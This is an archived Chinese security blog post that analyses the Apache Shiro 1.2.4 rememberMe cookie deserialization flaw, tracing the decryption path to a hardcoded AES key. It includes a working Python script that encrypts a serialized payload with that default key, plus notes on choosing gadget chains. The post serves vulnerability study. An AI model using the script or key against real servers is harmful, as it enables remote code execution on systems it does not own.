---
title: Java安全 - Shiro反序列化原理分析
author: Zjacky
blog_name: Zjacky Blog
blog_url: https://zjackky.github.io/
source_url: https://zjackky.github.io/post/java-safety-shiro-revitalization-principles-analysis-1wmw4g.html
published_at: '2023-12-14'
archived_at: '2027-01-02'
category: 01-web-security
tags:
- Zjacky
- Java安全
summary: Java安全 - Shiro反序列化原理分析ShiroShiro是一个强大且易用的Java安全框架，执行身份验证、授权、密码和会话管理。使用Shiro的易于理解的API，您可以快速、轻松地获得任何应用程序，从最小的移动应用程序到最大的网络和企业应用程序
  ‍ 原理‍ 我们从攻击的逆推来看看这个shiro​的代码 通过工具...
license: 版权归原作者所有
content_hash: sha256:49636d83f41093c9091a8ef1806fd5c0cda4029ae26ae253bf28a33f254ca3f4
---

> **原文标题**：Java安全 - Shiro反序列化原理分析
> **作者 / 博客**：Zjacky（[Zjacky Blog](https://zjackky.github.io/)）
> **原文链接**：<https://zjackky.github.io/post/java-safety-shiro-revitalization-principles-analysis-1wmw4g.html>
> **发布日期**：2023-12-14 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## Shiro

Shiro是一个强大且易用的Java安全框架，执行身份验证、授权、密码和会话管理。使用Shiro的易于理解的API，您可以快速、轻松地获得任何应用程序，从最小的移动应用程序到最大的网络和企业应用程序

‍

## 原理

‍

我们从攻击的逆推来看看这个`shiro`​的代码

通过工具代理到bp当中查看报文

这是执行了whoami的包

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312141449739.png)

​

基本上跟说的序列化的值在cookie里头一致，这个时候全局去搜索一下rememberMe这个字段

可以找到CookieRememberMeManager方法

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312141449334.png)

​

我们需要知道shiro是如何获取cookie的，通过上下文的跟踪看到了getCookie方法

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312141449456.png)

​

查找调用getCookie发现存在getRememberedSerializedIdentity方法

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312141449582.png)

​

‍

跟进getRememberedSerializedIdentity方法 看他对我们传入的cookie做了什么-> 先进行获取base64的cookie值

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312141449725.png)

​

然后进行了base64解密

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312141449927.png)

​

再往上跟找到`getRememberedPrincipals`​方法

将我们base64解密的值传入了`bytes`​数组中

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312141449053.png)

​

那么现在我们知道我们传入的cookie值会被base64解密，解密出来的值会去干嘛呢？

发现他走了`shiro-shiro-root-1.2.4\core\src\main\java\org\apache\shiro\mgt\AbstractRememberMeManager#convertBytesToPrincipals()`​这个方法，跟进

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312141449226.png)

就是对我们base64解密出来的字节再一次解密，解密后调用`deserialize`​来进行反序列化

‍

那么我们在shiro-web.jar下进行cookie利用的断点调试最后也是走到了这个原生的反序列化里头

找到`src/main/java/org/apache/shiro/io/DefaultSerializer#deserialize()#readobject()`​

```java
try {
    ObjectInputStream ois = new ClassResolvingObjectInputStream(bis);
    T deserialized = ois.readObject();
    ois.close();
    return deserialized;
}
```

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312141449322.png)

​

那么我们再来看这个对字节做了什么解密

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312141449621.png)

​

‍

他其实是个接口，但是参数名是加密值+密钥 ，那么这个密钥怎么获得的呢，跟进`getDecryptionCipherKey()`​方法

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312141449741.png)

​

发现是个常量

去找一下这个常量如何赋值

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312141449850.png)

​

发现在这里找到了`shiro-shiro-root-1.2.4\core\src\main\java\org\apache\shiro\mgt\AbstractRememberMeManager.java`​

再往上跟看是怎么把这个东西传进来的

在这里找到`shiro-shiro-root-1.2.4\core\src\main\java\org\apache\shiro\mgt\AbstractRememberMeManager#setCipherKey()`​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312141449009.png)

​

再往上跟 `shiro-shiro-root-1.2.4\core\src\main\java\org\apache\shiro\mgt\AbstractRememberMeManager#AbstractRememberMeManager`​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312141449290.png)

​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312141449463.png)

​

发现就是一个硬编码，整个Cookie的处理流程就跟完了，那么其实就是将从Cookie获取到的字节来去反序列化来打依赖，看有什么依赖打什么链(有CC就打CC 有CB就打CB)

‍

生成shiro的脚本

```python
import sys
import base64
import uuid
from random import Random
from Crypto.Cipher import AES

def get_file_data(filename):
    with open(filename, 'rb') as f:
        data = f.read()
    return data

def aes_enc(data):
    BS = AES.block_size
    pad = lambda s: s + ((BS - len(s) % BS) * chr(BS - len(s) % BS)).encode()
    key = "kPH+bIxk5D2deZiIxcaaaA=="
    mode = AES.MODE_CBC
    iv = uuid.uuid4().bytes
    encryptor = AES.new(base64.b64decode(key), mode, iv)
    ciphertext = base64.b64encode(iv + encryptor.encrypt(pad(data)))
    return ciphertext

def aes_dec(enc_data):
    enc_data = base64.b64decode(enc_data)
    unpad = lambda s: s[:s[-1]]
    key = "kPH+bIxk5D2deZiIxcaaaA=="
    mode = AES.MODE_CBC
    iv = enc_data[:16]
    encryptor = AES.new(base64.b64decode(key), mode, iv)
    plaintext = encryptor.decrypt(enc_data[16:])
    plaintext = unpad(plaintext)
    return plaintext

if __name__ == "__main__":
    data = get_file_data("ser.bin")
    print(aes_enc(data).decode())
```

打过去就OK了

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312141449586.png)

​

‍

总结一下就是 传入cookie->base64解密->(知道AES的key下可以恶意构造序列化的值)->打反序列化漏洞

‍

这里有个要注意的点

- Shiro类是不允许出现数组类，就是里头不能有数组，打CC6的时候`tranfromer`​有数组调用，所以无法打CC，要打的话就CC2+3+6 就是用`In`​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312141449774.png)

​

‍
